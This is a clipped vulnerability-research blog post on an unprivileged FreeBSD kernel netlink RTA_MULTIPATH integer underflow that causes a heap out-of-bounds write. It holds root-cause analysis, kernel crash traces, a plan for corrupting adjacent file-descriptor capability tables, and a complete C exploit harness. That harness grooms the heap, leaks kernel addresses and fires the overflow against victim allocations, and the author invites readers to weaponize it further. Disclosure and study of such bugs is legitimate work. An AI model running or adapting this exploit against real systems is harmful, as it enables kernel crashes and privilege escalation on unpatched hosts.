---
title: "'Delutaya' - FreeBSD Kernel netlink RTA-multipath OOB write"
source: https://ret2p.lt/2026/08/11/delutaya.html
source_host: ret2p.lt
clip_date: 2026-12-07T10:34:18+08:00
trace_id: 4194f0eb-f184-4e3c-89bb-31d852d3cdf4
content_hash: e9c6924f3f55fbaf2fed9fcb23d5fdbb566ee1ccf91001133346d5f051bd4642
status: synced
tags: []
series: null
feed_source: ret2p·漏洞研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 42f75244-d011-8182-afe9-ef810186e713
ioc:
  cves: []
  cwes:
    - CWE-269
  hashes: []
  domains: []
  tools: []
  techniques: []
---

###### Dedicated to Delutaya, one of the hardest workers out there. And so much more.

## Preface

A simple integer underflow in FreeBSD’s netlink RTA_MULTIPATH code. A uint16 leading to a kernel heap OOB write.

This OOB write primitive was demonstrably able to reach adjacent `malloc-8192` heap memory. uid=0 and Capsicum rights bypass are… difficult. Clankers say it’s “structurally unreachable.” Then again, when was a clanker ever good at math?

This is a unique bug that got disclosed to ZDI before I disclosed to ZDI - the only netlink attribute parser with the specific vulnerable pattern of `uint16_t data_len` + length bounded loop + per-record `NL_ITEM_ALIGN` subtraction. Every other parser I and my clanker went over used a signed `int`, `NLA_FOREACH`, or didn’t loop.

This is how I found it, and this is what it can do.

If you can’t tell, bl4sty’s “only lollersk8rs pwn FreeBSD” inspired me.

## Discovery

Inspired by bl4sty’s “only lollersk8rs pwn FreeBSD”, I went out in search of vulnerabilities. I did not come back empty handed. Discovery was relatively straightforward using Opus 4.8; though I was late to the party and missed out on the paycheck.

Via a source-wide tree sweep of `sys/netlink/`, `sys/net/route/`, `sys/netinet*/`, `sys/netlink/netlink_generic.c`, I came back with this - the only netlink parser with this *specific vulnerable pattern* (detailed above.) This was done with my `static-vulnerability-researcher` agent.

## Root Cause Analysis

`/sys/netlink/route/rt.c` `nlattr_get_multipath` (434-478.) Each step was verifiably confirmed in source code. We’ll get to that later.

It’s reachable through `rtnl_handle_getroute` registered in the command table at rt.c:110-1115. By comparison, NEWROUTE/DELROUTE set `.priv = PRIV_NET_ROUTE` (rt.c:1120, 1127), GETROUTE does not.

A single `sendto()` of a crafted `RTM_GETROUTE` reaches our vulnerable code.

```swift
panic: general protection fault
…
#7  set_scope6 (sa=0xffff00000000, ifp=0xfffff8000332d800)
    at /usr/src/sys/netlink/route/rt.c:388
#8  post_p_rtnh (_attrs=0xfffffe006bf7c2e4, npt=<optimized out>)
    at /usr/src/sys/netlink/route/rt.c:423
#9  nl_parse_header (hdr@entry=0xfffffe006bf7b27c, len=9,
    parser=<mpath_parser>, npt=0xfffffe00692dedc0,
    target=0xfffffe006bf7c2e4, target@entry=0xfffffdfc72df33e4)
    at /usr/src/sys/netlink/netlink_message_parser.h:276
#10 nlattr_get_multipath (nla=<optimized out>, npt=0xfffffe00692dedc0,
    arg=<optimized out>, target=0xfffffe00692debb0)
    at /usr/src/sys/netlink/route/rt.c:459
        mpnh = 0xff
        data_len = 64969
        mp = 0xfffffe006bf7be5c
        rtnh = 0xfffffe006bf7b27c
…
#17 nl_process_nbuf (nb=0xfffffe006bf7b000, nlp=0xfffff80005047200)
    at /usr/src/sys/netlink/netlink_io.c:354
        msglen = 3644
        nw = { … }
        npt = { lb = { base = 0xfffffe006bf7be5c "1",
                       offset = 80, size = 1152 },
                nlp = 0xfffff80005047200, nw = 0xfffffe00692ded40,
                hdr = 0xfffffe006bf7b01c, … }
```

`sys/netlink/route/rt.c` `nlattr_get_multipath()` (rt.c:434-478). Confirmed at each step in the source.

| #   | Site | Snippet | Observation |
| --- | --- | --- | --- |
| 1   | rt.c:439 | `uint16_t data_len, len;` | `data_len` is unsigned 16-bit. |
| 2   | rt.c:443 | `data_len = nla->nla_len - sizeof(struct nlattr);` | If user supplies `nla_len = 13`, `data_len = 9`. |
| 3   | rt.c:444 | `max_nhops = data_len / sizeof(struct rtnexthop);` | `max_nhops = 9 / 8 = 1`. |
| 4   | rt.c:446 | `mp = npt_alloc(npt, (max_nhops + 2) * sizeof(struct rta_mpath_nh));` | **Allocated 72 bytes** (3 × 24). |
| 5   | rt.c:449 | `for (rtnh = (struct rtnexthop *)(nla+1); data_len > 0; ) {` | Loop bound is the uint16 underflowed `data_len`. |
| 6   | rt.c:452-453 | `if (rtnh_len <= sizeof(*rtnh) \| rtnh_len > data_len) return EINVAL;` | For first record: `rtnh_len=9 > data_len=9` is **false** → guard bypassed. |
| 7   | rt.c:467 | `len = NL_ITEM_ALIGN(rtnh->rtnh_len);` | `NL_ITEM_ALIGN_SIZE = sizeof(uint32_t) = 4` (netlink.h:197). `align_up(9, 4) = 12`. |
| 8   | rt.c:468 | `data_len -= len;` | `9 - 12` underflows `uint16_t` to `0xFFF7`. Loop iterates again. |
| 9   | (off-site) | npt_alloc; netlink_io.c:341-342 | `lb.base = &nb->data[roundup2(datalen, 8)]` — the per-parse scratch buffer `lb` is **not separately malloc’d**, it is the *tail of the `nb` receive buffer*. |

> The loop walks past the intended 3-slot `rta_mpath_nh` array, writing one 24-byte `rta_mpath_nh` per “fake” rtnexthop in the message, and continues into whatever lies past `mp` in memory.

## True Facts (Real and Verified!)

#### aka trufax

1.  **`data_len = 64969 = 0xFDC9` at frame #10.** Decoding the underflow: starting from 9, each iteration subtracts 12; reaching `0xFDC9` requires 48 iterations. `mp->num_nhops = 49` at panic (frame 10 local) corroborates: the 49th iteration is in flight.
2.  **`mp == npt->lb.base == 0xfffffe006bf7be5c` and `lb.size = 1152`** (frame 17). The 72-byte `mp` lives at offset 80 inside the 1152-byte linear buffer; the lb is the tail of the receive buffer `nb` (netlink_io.c:341-342).
3.  **The mpnh that panicked is `0xfffffe006bf7c2e4` = `mp + 1160`.** lb ends at `lb.base + 1152 = mp + 1072` (since `mp = lb.base + 0` and `lb.size = 1152`). The OOB slot is therefore **88 bytes past the lb end**— well past lb, but inside the `malloc-8192` chunk tail that backs `nb` (see “Allocation topology” below).
4.  **The pointer read by set_scope6 was `sa = 0x0000ffff00000000`.** This is `attrs->gw` of the runaway slot; **the parser never wrote `gw`** (no nested `RTA_GATEWAY` was present in our crafted rtnexthop), so the field contained uninitialised heap data left over from previous use of the malloc-8192 chunk tail. set_scope6 dereferenced it blindly → GPF. Note: `set_scope6` has `if (sa != NULL && sa->sa_family == AF_INET6 && ifp != NULL)` (line 388); due to C short-circuit `&&` left-to-right evaluation, the `sa->sa_family` deref is reached *before* the `ifp != NULL` check, so `ifindex=0` (which sets `ifp = NULL`) does **not** prevent the crash — only a NULL `sa` does. In `vmcore.0` and `vmcore.1` the chunk tail consistently holds `0x0000ffff00000000` at that offset (a deterministic signature of previous malloc-8192 occupancy), so the panic is reproducible. When the chunk tail is zeroed at that offset, the parser walks further — see “OOB reach” below.
5.  **The call chain is fully unprivileged:** `sendto(AF_NETLINK) → netlink taskqueue → nl_process_nbuf → nl_receive_message → rtnl_handle_message → rtnl_handle_getroute → nl_parse_nlmsg → nl_parse_header → nl_parse_attrs_raw → nlattr_get_multipath → nl_parse_header → post_p_rtnh → set_scope6 → GPF`.

Now we get to where I got blocked. Allocation topology.

## Memory Management and the Allocation Topology of the Exploit Primitives

| Object | Size | Allocated via | Zone | Evidence |
| --- | --- | --- | --- | --- |
| `mp` (intended 72 B) | 72 B | `npt_alloc(npt, …)` → `lb` slice | none directly — it’s inside `nb` | `mp == lb.base` in core.txt frame 17 |
| `lb` (1152 B) | 1152 B | `&nb->data[roundup2(datalen, 8)]` (netlink_io.c:341) | inside `nb` | frame 17 |
| `nb` (28 + 4800 B = 4828 B) | 4828 B | `malloc(sizeof(nl_buf)+len, M_NETLINK, M_WAITOK)` (netlink_io.c:64) | **malloc-8192** in `M_NETLINK` | netlink_io.c:64; rounding 4828 → 8192 (umalloc’s smallest bucket ≥ 4828) |
| `nl_buf` header | 28 B | (same malloc) | —   | netlink_var.h:46-52 (TAILQ_ENTRY + 3 × u_int + flex, no trailing pad because `data[]` is char) |

`nl_buf.buflen = 4800`. `sizeof(nl_buf) = 28` (16 B `TAILQ_ENTRY` + 3 × 4 B `u_int`; the trailing `char data[]` is 1-byte-aligned so no padding). Total malloc request `= 28 + 4800 = 4828`, which umalloc rounds up to the **malloc-8192** size class (the smallest bucket ≥ 4828). So the OOB write traverses:

1.  **First 992 bytes past the intended 72-byte `mp` (offsets mp+72.. mp+1063):** still inside `lb`, no useful corruption (unused space in the linear-buffer slice). Each record writes a controlled `ifp` (8 B), `flags` (1 B), `weight` (1 B) at fixed slot offsets, leaving `gw` (8 B) and 6 B of padding untouched.
2.  **Offsets mp+1064.. mp+3355 (≈ 2292 B):** past `lb` but **inside the same malloc-8192 chunk tail** (chunk is 8192 B; nb uses 4828 B; 8192 − 4828 = 3364 B of unused chunk space). In our `ifindex=1` runs (`vmcore.0`, `vmcore.1`), the iter-48 panic landed here.
3.  **Offsets mp+3356.. (past end of chunk):** finally into the **adjacent heap object** in the heap. In `vmcore.2` (the `ifindex=0` spam run) the parser walked 188 iters through the chunk tail and into the first adjacent object, which is `malloc-4096` (its second 4K page was unmapped, hence the `vm_fault_lookup` panic at 0xfffffe006bf4b000). This is where any *useful* corruption of a different kernel object could happen, and the in-tree harness was already spraying `fdescenttbl` / `M_FILECAPS` buffers into exactly this zone.

Doesn’t seem that promising, does it?

## Useful Idiot

##### Go listen to the same song by TOOL while reading this part.

Each runaway record writes 24 bytes: `rta_mpath_nh = { gw, ifp, flags, weight, pad[6] }`. The `gw` field is **only** written if the rtnexthop carries a nested `RTA_GATEWAY` (or `RTA_VIA`) attribute; otherwise it is left untouched. The `ifp` field is written by `nlf_get_ifpz` (nl_mpath→ifnet lookup), so the attacker picks from a small enumerable set of ifp values (one per live interface in the jail), or NULL for `ifindex=0`. `flags` / `weight` (2 bytes total per record) are fully attacker-controlled.

Concretely, per OOB slot the writes are:

-   8 B `gw` — UNTOUCHED unless we put a nested RTA_GATEWAY in the rtnexthop, in which case the kernel writes a `struct sockaddr *` pointing into the lb (or, on certain code paths, into the mbuf data) with the IP we specified.
-   8 B `ifp` — one of a known set of kernel pointers (loopback = `0xfffff8000332d800` in our run, or NULL for ifindex=0).
-   1 B `flags` — controlled (`rtnh_flags`).
-   1 B `weight` — controlled (`rtnh_hops`).
-   6 B `pad` — untouched.

The first OOB write that crossed `nb` ’s intended end in our run (iter 48, `ifindex=1`) **crashed in set_scope6 because the read-back of `gw` (= garbage) was a non-NULL bad pointer**. This is a quirk of the *uninitialised `gw` field* colliding with the post-processing callback; it is **not** a useful primitive on its own.

**Two paths** to turn it into a real write:

(a) **Provide a nested RTA_GATEWAY in every rtnexthop.** Each rtnh_len then grows from 9 to ~16+ (4 B nla header + 4 B IPv4 family + 4 B IPv4 = ~12 B of nested data; rtnh_len=20). `NL_ITEM_ALIGN(20) = 20`, so each iter consumes 20 B from `data_len`. The underflow rate changes but the runaway remains. `gw` is now a real `sockaddr *` and `set_scope6` succeeds. **However this is structurally blocked by the bug’s own guard**: the underflow requires `rtnh_len` such that `NL_ITEM_ALIGN(rtnh_len) > rtnh_len` (i.e., rtnh_len=9) **and** `rtnh_len ≤ data_len` (= 9 for `nla_len=13`). Any `rtnh_len` large enough to include a 4-byte nlattr header + 4-byte IPv4 payload (≥ 16) has `NL_ITEM_ALIGN(16) = 16`, which does NOT underflow. You cannot add a nested gateway without breaking the underflow. (b) **Pre-groom the malloc-8192 chunk tail so `attrs->gw` is NULL at the iter that lands past `lb` end.** Heap-state dependent: in our VM, the chunk tail at that offset consistently holds `0x0000ffff00000000` (a deterministic kernel-data signature visible in both `vmcore.0` and `vmcore.1`). When a fresh chunk (zeroed page) is used, `attrs->gw = NULL` and the parser runs to completion with no `set_scope6` panic.

**The (b) case is what I ended up hittng (see below):** after ~200 spam triggers of the `ifindex=0` variant (which writes NULL ifp into the chunk tail, gradually zeroing it), a trigger landed on a chunk whose tail was zeroed, and the parser walked **189 iterations** (instead of 48) before faulting — the fault was in `nlf_get_u8` writing into the second 4K page of the *adjacent* chunk, which was unmapped.

## Case B: OOB Reach Into Adjacent chunk

-   200 `ifindex=0` triggers in a tight loop, one of which landed on a chunk with a zeroed tail.
-   `mp = 0xfffffe006bf49e4c`, `mp->num_nhops = 0xbd` (= 189).
-   `data_len = 63289 = 0xF719`. Decoding the underflow: starting from 9, each iter subtracts 12; reaching 0xF719 requires **188 iterations**, the 189th was in flight when the parser faulted.
-   The OOB walks: `lb` (mp+0..mp+1151) → `nb` chunk tail (mp+1152..mp+4892) → **first adjacent object** (mp+4893..mp+8K) → fault on second 4K page of adjacent object.
-   The first adjacent object is **only the first 4K page is mapped** (the second 4K is unmapped) — i.e. it is a `malloc-4096` allocation, **not** `malloc-8192`. The OOB primitive has now reached `malloc-4096` (the same zone the in-tree harness’s `fdescenttbl` spray targets).

Honestly, either with better prompting or more steering on my part (this was around the time burnout started to kick in) - I believe that this could’ve been turned into a solid LPE. Alas, my lazy, burnt-out ass was being gaslit by the evil clanker that that the achievable upper bound is DoS + heap corruption primitive into `M_NETLINK` ’s `malloc-8192` region, with no reachable escalation target.

I’d love to be proven wrong.

**What the OOB *can* overwrite in an adjacent `fdescenttbl`:**

-   `fdt_ofiles[0].fde_caps.fc_rights[0]` (16 B cap_rights) — bytes 4..15
-   `fdt_ofiles[0].fde_caps.fc_ioctls` (8 B kernel pointer) — at offset 28 of fdesc\[0\] = adjacent + 36, hit by nhops\[189\].ifp
-   `fdt_ofiles[0].fde_caps.fc_fcntls` (4 B allowed-fcntl bitmask) — at offset 36 of fdesc\[0\] = adjacent + 44, hit by nhops\[190.ifp high bytes
-   `fdt_ofiles[0].fde_flags` (1 B FD_CLOEXEC etc.) — at offset 40, hit by nhops\[190.ifp byte 4
-   Alternating hits to subsequent fdesc entries (every 2 nhops covers 1 fdesc because 2·24 = 48 = sizeof(filedescent))

So with 49 OOB slots (nhops\[187..235\]) walking through the adjacent fdescenttbl, we cover ~24 fdesc entries. None of the writes hit `fde_file` directly, but they hit capability-rights fields.

1.  **Capsicum-rights bypass is plausible.** `fc_rights` is the per-fd capability rights (a 16-byte bitfield). Setting it to a kernel pointer like `loopback_ifp = 0xfffff800032ae800` likely sets many capability bits, removing Capsicum restrictions on the affected fds. CWE-269 (improper privilege management) at minimum. Not uid=0 LPE.
2.  **`fc_ioctls` pointer corruption could be more interesting**— `fc_ioctls` is a kernel pointer to an array of allowed ioctl numbers. Setting it to `loopback_ifp` makes the kernel read `loopback_ifp` ’s bytes as the ioctl whitelist. Combined with `fc_nioctls` corruption (sets the array size), this could lead to OOB reads from `loopback_ifp` or to allowing ioctls that should be denied. Still not uid=0 LPE, however.
3.  **`fde_file` direct overwrite is structurally unreachable** (4-byte misalignment). To hit it, the trigger would need a non-12-multiple record count, or the harness would need to add padding bytes that change `datalen mod 24`. Adding 4 bytes of padding to a 3644-byte message would give `datalen=3648`, `roundup2=3648`, mod 24 = 0, still not 20. Adding 16 bytes (`datalen=3660`, mod 24 = 12) doesn’t help either. **Confirmed: no padding makes nhops\[N\] align to adjacent+0.**
4.  **A cred-adjacent object is required for uid=0 LPE.**

So we can possibly remove Capsicum restrictions on affected fds, but where from there…?

That, dear reader, is for you to decide. I provide the full PoC code below

## PoC

```cpp
/*
 * netlink_lpe_amd64.c - FreeBSD 15.0-RELEASE-p9 (amd64) netlink RTA_MULTIPATH
 * heap-OOB weaponization harness.
 *
 *   Bug: sys/netlink/route/rt.c:nlattr_get_multipath() uint16 data_len underflow
 *        -> runaway OOB write of 24-byte rta_mpath_nh records past a 3-slot
 *        npt_alloc, off the nl_buf parse arena into the next malloc-zone object.
 *        Unprivileged single RTM_GETROUTE.
 *
 *   Per record: [gw:8][ifp:8][flags:1][weight:1][pad:6].  gw only written with a
 *   nested RTA_GATEWAY; ifp = ifnet of rtnh_ifindex (0 -> NULL); flags/weight are
 *   2 fully attacker-controlled bytes.  Records land at addr == 4 (mod 8), so an
 *   8-byte ifp/gw write TRANSPOSES: prev_slot.high32 = val.low32 and
 *   next_slot.low32 = val.high32.  ifp/gw are kernel pointers => high32 is a huge
 *   value (0xfffffe00 heap / 0xffffffff8 text), never a small integer.
 *
 * Primitives:
 *   - SCM_RIGHTS MSG_PEEK leak: page-aligned malloc-4096 (M_FILECAPS) buffer
 *     whose kernel address we read back.  scm_peek() returns the buffer base.
 *   - Deterministic LIFO groom (CPU0): place victim then nl_buf in W+0x1000, W.
 *   - Parameterized OOB fire: K_real records, ifindex (-> ifp), pad (-> R).
 *
 * Phases:
 *   1            groom stats
 *   2            nl_buf placement into chosen hole W
 *   3 K pad ifx  victim = fdescenttbl(64) in W+0x1000; fire; hold (gdb proof: fdt_nfiles)
 *   4 K pad ifx  victim = blocked readv() uio in W+0x1000; fire; hold (gdb proof: uio_segflg)
 *
 * Build: cc -O2 -o netlink_lpe_amd64 netlink_lpe_amd64.c
 */
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/cpuset.h>
#include <sys/resource.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/uio.h>
#include <stdint.h>
#include <string.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>

#ifndef AF_NETLINK
#define AF_NETLINK 38
#endif
#define NETLINK_ROUTE 0
#define NLM_F_REQUEST 0x01
#define RTM_GETROUTE 26
#define RTA_MULTIPATH 9

#define NFD 85            /* 85*48 = 4080 -> malloc-4096 */
#define POOL 700

static int g_fds[NFD];

static void pin0(void){ cpuset_t c; CPU_ZERO(&c); CPU_SET(0,&c);
	cpuset_setaffinity(CPU_LEVEL_WHICH,CPU_WHICH_PID,-1,sizeof(c),&c); }
static void put16(uint8_t*b,size_t o,uint16_t v){memcpy(b+o,&v,2);}
static void put32(uint8_t*b,size_t o,uint32_t v){memcpy(b+o,&v,4);}

/* --- SCM malloc-4096 spray + kernel-pointer leak ----------------------- */
static int scm_send(int s){
	char cb[CMSG_SPACE(sizeof(int)*NFD)]; memset(cb,0,sizeof(cb));
	char d='A'; struct iovec iov={.iov_base=&d,.iov_len=1};
	struct msghdr mh; memset(&mh,0,sizeof(mh));
	mh.msg_iov=&iov; mh.msg_iovlen=1; mh.msg_control=cb; mh.msg_controllen=sizeof(cb);
	struct cmsghdr*c=CMSG_FIRSTHDR(&mh);
	c->cmsg_level=SOL_SOCKET;c->cmsg_type=SCM_RIGHTS;c->cmsg_len=CMSG_LEN(sizeof(int)*NFD);
	int*p=(int*)CMSG_DATA(c);for(int i=0;i<NFD;i++)p[i]=g_fds[i];
	return sendmsg(s,&mh,0)>=0;
}
static uint64_t scm_peek(int r){
	char rd[8]; size_t rl=CMSG_SPACE((size_t)64*NFD)+256; char*rc=calloc(1,rl);
	struct iovec iov={.iov_base=rd,.iov_len=8};
	struct msghdr mh;memset(&mh,0,sizeof(mh));
	mh.msg_iov=&iov;mh.msg_iovlen=1;mh.msg_control=rc;mh.msg_controllen=rl;
	uint64_t v=0;if(recvmsg(r,&mh,MSG_PEEK|MSG_DONTWAIT)>=0){
		struct cmsghdr*c=CMSG_FIRSTHDR(&mh);
		if(c&&(size_t)(c->cmsg_len-CMSG_LEN(0))>=8)memcpy(&v,CMSG_DATA(c),8);
	}
	free(rc); return v;
}
static void scm_free(int r){
	char rd[8]; size_t rl=CMSG_SPACE((size_t)64*NFD)+256; char*rc=calloc(1,rl);
	struct iovec iov={.iov_base=rd,.iov_len=8};
	struct msghdr mh;memset(&mh,0,sizeof(mh));
	mh.msg_iov=&iov;mh.msg_iovlen=1;mh.msg_control=rc;mh.msg_controllen=rl;
	if(recvmsg(r,&mh,MSG_DONTWAIT)>=0){
		struct cmsghdr*c=CMSG_FIRSTHDR(&mh);
		if(c){int*fp=(int*)CMSG_DATA(c);int n=(c->cmsg_len-CMSG_LEN(0))/sizeof(int);for(int i=0;i<n;i++)close(fp[i]);}
	}
	free(rc);
}

/* --- the overflow ------------------------------------------------------- */
/* K_real records (rtnh_len=9 -> underflow), each ifindex -> ifp; then a zero
 * stop-record; then `pad` trailing zero bytes (to tune R = roundup2(msglen,8)). */
static int build_msg(uint8_t**out,int K,uint32_t ifindex,int pad){
	size_t attr_off=28, first=32;
	size_t recs=(size_t)12*K;
	size_t total=first+recs+12+(size_t)pad;  /* +12 stop record (zeroed) */
	uint8_t*b=calloc(1,total);
	put32(b,0,(uint32_t)total); put16(b,4,RTM_GETROUTE); put16(b,6,NLM_F_REQUEST);
	put32(b,8,1); b[16]=2;
	put16(b,attr_off+0,13); put16(b,attr_off+2,RTA_MULTIPATH);  /* data_len=9 */
	for(int i=0;i<K;i++){
		size_t p=first+(size_t)12*i;
		put16(b,p+0,9);             /* rtnh_len = 9 */
		b[p+2]=0xAA;                /* rtnh_flags -> rta_mpath_nh.rtnh_flags (off16) marker */
		b[p+3]=0xBB;                /* rtnh_hops  -> rta_mpath_nh.rtnh_weight (off17) marker */
		put32(b,p+4,ifindex);       /* ifp=ifnet(ifindex) on EVERY record (transpose probe) */
		b[p+8]=0xff;                /* nested byte nonzero -> NLA_FOREACH skips */
	}
	*out=b; return (int)total;
}
static int nl_open(void){ return socket(AF_NETLINK,SOCK_RAW,NETLINK_ROUTE); }
static ssize_t nl_fire(int s,uint8_t*msg,int total){
	struct {uint8_t l,f;uint16_t pad;uint32_t pid,grp;} dst; memset(&dst,0,sizeof(dst));
	dst.l=sizeof(dst); dst.f=AF_NETLINK;
	return sendto(s,msg,total,0,(void*)&dst,sizeof(dst));
}

static int cmp64(const void*a,const void*b){uint64_t x=*(const uint64_t*)a,y=*(const uint64_t*)b;return x<y?-1:x>y?1:0;}

/* ----------------------------------------------------------------------- */
static void phase1(void){
	printf("[phase1] malloc-4096 page-alignment / contiguity / LIFO\n");
	int (*pr)[2]=calloc(POOL,sizeof(int[2]));
	uint64_t *a=calloc(POOL,sizeof(uint64_t)); int np=0;
	for(int i=0;i<POOL;i++){if(socketpair(AF_UNIX,SOCK_STREAM,0,pr[i])<0)break;if(!scm_send(pr[i][0]))break;a[i]=scm_peek(pr[i][1]);np++;}
	int aligned=0; for(int i=0;i<np;i++) if((a[i]&0xfff)==0) aligned++;
	uint64_t *s=malloc(np*8); memcpy(s,a,np*8); qsort(s,np,8,cmp64);
	int adj=0,best=np?1:0,run=np?1:0; for(int i=1;i<np;i++){ if(s[i]-s[i-1]==0x1000){adj++;run++;if(run>best)best=run;}else run=1; }
	printf("  leaked=%d page_aligned=%d adjacent_pairs=%d longest_contig_run=%d\n",np,aligned,adj,best);
	int reuse=0,tr=0;
	for(int t=0;t<40;t++){ int idx=80+t*3; if(idx>=np-2)break; uint64_t hole=a[idx]; if(!hole)continue;
		scm_free(pr[idx][1]); int nv[2]; if(socketpair(AF_UNIX,SOCK_STREAM,0,nv)<0)break; scm_send(nv[0]);
		uint64_t g=scm_peek(nv[1]); tr++; if(g==hole)reuse++; }
	printf("  intra-proc LIFO reuse: %d/%d (deterministic groom primitive)\n",reuse,tr);
}

static void phase2(void){
	printf("[phase2] nl_buf reuses freed hole W; OOB reaches W+0x1000 (safe: holes)\n");
	int ns=nl_open(); uint8_t*msg; int total=build_msg(&msg,200,0,0);
	uint8_t*w; build_msg(&w,1,0,0); nl_fire(ns,w,16); usleep(50000);
	int (*pr)[2]=calloc(POOL,sizeof(int[2])); uint64_t *a=calloc(POOL,sizeof(uint64_t)); int np=0;
	for(int i=0;i<POOL;i++){if(socketpair(AF_UNIX,SOCK_STREAM,0,pr[i])<0)break;if(!scm_send(pr[i][0]))break;a[i]=scm_peek(pr[i][1]);np++;}
	int hit=0,tr=0;
	for(int t=0;t<20;t++){
		int li=-1,ui=-1; for(int i=0;i<np&&li<0;i++){ if(!a[i])continue; for(int j=0;j<np;j++) if(a[j]==a[i]+0x1000){li=i;ui=j;break;} }
		if(li<0)break; uint64_t W=a[li]; a[li]=a[ui]=0;
		scm_free(pr[ui][1]); scm_free(pr[li][1]);
		nl_fire(ns,msg,total); usleep(120000);
		int x[2]; socketpair(AF_UNIX,SOCK_STREAM,0,x); scm_send(x[0]); uint64_t q=scm_peek(x[1]);
		tr++; if(q==W+0x1000)hit++;
	}
	printf("  nl_buf placed at chosen hole W: %d/%d trials (probe found nl_buf holding W)\n",hit,tr);
}

/* shared groom: find contiguous (W, W+0x1000); free W+0x1000; let the victim
 * child reuse it; probe; free W; fire OOB into W (overflows into W+0x1000). */
struct sh { volatile int go, ready, done; volatile uint64_t info; };
static struct sh *S;
/* victim child #3: grow fd table to 64 entries -> malloc-4096 fdescenttbl */
static void victim_fdtable(void){
	pin0();
	int dn=open("/dev/null",O_RDONLY);
	while(dup(dn)<19) ;            /* fill the initial 20-entry table (fds 0..19) */
	S->ready=1;
	while(!S->go) usleep(50);
	dup(dn);                        /* fd 19/20 -> grow to 64 -> malloc-4096 table */
	S->done=1;
	for(;;) pause();                /* hold the corrupted table alive */
}

/* victim child #4: readv() on an empty pipe with ~253 iovecs -> malloc-4096 uio
 * held (blocked in pipe_read) for the whole exploit. */
static void victim_uio(void){
	pin0();
	int pf[2]; pipe(pf);            /* read end empty -> readv blocks */
	static struct iovec iov[253];
	static char buf[8];
	for(int i=0;i<253;i++){ iov[i].iov_base=buf; iov[i].iov_len=0; }
	iov[0].iov_len=1;               /* resid=1 so it blocks waiting for data */
	S->ready=1;
	while(!S->go) usleep(50);
	S->done=1;
	readv(pf[0],iov,253);           /* allocates malloc-4096 uio, blocks */
	for(;;) pause();
}

static void groom_and_fire(int which,int K,int pad,uint32_t ifindex){
	S=mmap(NULL,sizeof(*S),PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANON,-1,0); memset(S,0,sizeof(*S));
	pid_t kid=fork();
	if(kid==0){ if(which==3) victim_fdtable(); else victim_uio(); _exit(0); }

	int dn=open("/dev/null",O_RDONLY); for(int i=0;i<NFD;i++)g_fds[i]=dup(dn);
	int ns=nl_open(); uint8_t*msg; int total=build_msg(&msg,K,ifindex,pad);
	uint8_t*w; build_msg(&w,1,0,0); nl_fire(ns,w,16); usleep(50000);  /* warm netlink */

	int (*pr)[2]=calloc(POOL,sizeof(int[2])); uint64_t *a=calloc(POOL,sizeof(uint64_t)); int np=0;
	for(int i=0;i<POOL;i++){if(socketpair(AF_UNIX,SOCK_STREAM,0,pr[i])<0)break;if(!scm_send(pr[i][0]))break;a[i]=scm_peek(pr[i][1]);np++;}
	int li=-1,ui=-1; for(int i=0;i<np&&li<0;i++){ if(!a[i])continue; for(int j=0;j<np;j++) if(a[j]==a[i]+0x1000){li=i;ui=j;break;} }
	if(li<0){printf("  no contiguous pair\n");kill(kid,9);return;}
	uint64_t W=a[li];
	while(!S->ready) usleep(50);
	scm_free(pr[ui][1]);            /* free W+0x1000 */
	S->go=1; while(!S->done) usleep(20);  /* victim allocates -> reuses W+0x1000 */
	usleep(80000);
	int pb[2]; socketpair(AF_UNIX,SOCK_STREAM,0,pb); scm_send(pb[0]); uint64_t paddr=scm_peek(pb[1]);
	if(paddr==W+0x1000){ printf("  groom miss (victim did not take W+0x1000) -> abort\n"); kill(kid,9); return; }
	scm_free(pr[li][1]);            /* free W */
	int R = ((total+7)&~7);
	ssize_t n=nl_fire(ns,msg,total);
	printf("  W=%#018lx victim_page=%#018lx total=%d R=%d K=%d pad=%d ifx=%u sent=%zd\n",
	    (unsigned long)W,(unsigned long)(W+0x1000),total,R,K,pad,ifindex,n);
	printf("  >>> GDBADDR victim=%#018lx <<<\n",(unsigned long)(W+0x1000));
	fflush(stdout);
	usleep(200000);
	printf("  fired; holding state for gdb inspection (sleep 150s)\n"); fflush(stdout);
	sleep(150);
	kill(kid,9);
}

int main(int argc,char**argv){
	setvbuf(stdout,NULL,_IONBF,0);
	struct rlimit rl={.rlim_cur=60000,.rlim_max=60000}; setrlimit(RLIMIT_NOFILE,&rl);
	pin0();
	int phase=(argc>1)?atoi(argv[1]):1;
	printf("[netlink_lpe_amd64] uid=%d phase=%d\n",(int)getuid(),phase);
	if(phase==1){ int dn=open("/dev/null",O_RDONLY); for(int i=0;i<NFD;i++)g_fds[i]=dup(dn); phase1(); }
	else if(phase==2){ int dn=open("/dev/null",O_RDONLY); for(int i=0;i<NFD;i++)g_fds[i]=dup(dn); phase2(); }
	else if(phase==3||phase==4){
		int K=(argc>2)?atoi(argv[2]):180;
		int pad=(argc>3)?atoi(argv[3]):0;
		uint32_t ifx=(argc>4)?(uint32_t)atoi(argv[4]):1;
		groom_and_fire(phase,K,pad,ifx);
	}
	return 0;
}

```

## Thoughts

Shame that it was a collision. Makes the nth one by now. Regardless, it was a fun learning experience and I may revisit this later with more knowledge and see if I can actually turn this into `uid=0`.

It was a fun learning experience but didn’t happen during the greatest time in my life, so I waited a bit too long to disclose the vulnerability. Shit happens. No idea what CVE this is assigned, if any.

If you can weaponize this (cc: bl4sty) I’d love to see.

gr33tz to el8s, fuck1ngs to lam3rz!
